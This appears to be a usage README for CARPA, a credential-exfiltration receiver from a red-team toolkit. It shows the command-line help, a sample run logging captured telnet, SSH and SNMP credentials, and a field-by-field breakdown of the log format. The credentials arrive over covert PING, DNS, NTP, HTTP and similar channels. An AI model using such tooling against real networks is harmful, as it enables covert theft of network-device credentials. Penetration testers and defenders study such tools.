# CARPA Usage
***
## Help
```
pi@carpa:/home/pi/circo/carpa$ sudo ./carpa.py
  ____    _    ____  ____   _
 / ___|  / \  |  _ \|  _ \ / \
| |     / _ \ | |_) | |_) / _ \
| |___ / ___ \|  _ <|  __/ ___ \
 \____/_/   \_\_| \_\_| /_/   \_\


Author: Emilio / @ekio_jp
Version: 1.5

usage: carpa.py [-h] [-v] [-p <plugin.ini>] -i <eth0> -f <file>

optional arguments:
  -h, --help       show this help message and exit
  -v, --verbose    Enable Debugging
  -p <plugin.ini>  Plugin File (faraday.ini)
  -i <eth0>        Sniff Interface
  -f <file>        Output File
pi@carpa:/home/pi/circo/carpa$
```
## Running with [Faraday](https://github.com/infobyte/faraday) Integration
```
pi@carpa:/home/pi/circo/carpa$ sudo ./carpa.py -v -p plugin.ini -i eth0 -f credentials.txt
  ____    _    ____  ____   _
 / ___|  / \  |  _ \|  _ \ / \
| |     / _ \ | |_) | |_) / _ \
| |___ / ___ \|  _ <|  __/ ___ \
 \____/_/   \_\_| \_\_| /_/   \_\


Author: Emilio / @ekio_jp
Version: 1.5

Listening.....
INFO: Login to Faraday OK
2019-10-28 15:05:15 PING:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:05:32 TRACE:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:05:35 DNS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:05:50 HTTP:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:09 PDNS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:10 HTTPS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:13 PDNS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:19 PDNS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:24 PDNS:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:24 NTP:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
2019-10-28 15:06:37 PING:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:06:53 DNS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:06:54 TRACE:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:04 HTTP:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:18 PDNS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:19 HTTPS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:22 PDNS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:27 PDNS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:32 NTP:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:33 PDNS:200.200.200.200:t,e,s3cr3t,10.10.10.99
2019-10-28 15:07:45 PING:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:00 DNS:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:00 TRACE:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:13 HTTP:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:24 HTTPS:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:27 PDNS:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:33 PDNS:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:36 NTP:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:39 PDNS:200.200.200.200:p,C0muun1tY,10.10.10.99
2019-10-28 15:08:45 PDNS:200.200.200.200:p,C0muun1tY,10.10.10.99
^C
root@carpa:/home/pi/circo/carpa$
```

## Format
```
2019-10-28 15:05:15 PING:200.200.200.200:t,netadm,p@ssw0rd!,10.10.10.99
```
### Timestamp we receive the credential
```
2019-10-28 15:05:15
```
### Exfiltration Technique Used (PING, DNS, TRACE, HTTP, HTTPS, PDNS, NTP)
```
PING
```
### Source IP (public side)
```
200.200.200.200
```
### Protocol Used: telnet (t), ssh (s), snmp (p) or (n) net-creds
```
t
```
### Username
```
netadm
```
### Password
```
p@ssw0rd!
```
### Internal Automation IP address
```
10.10.10.99
```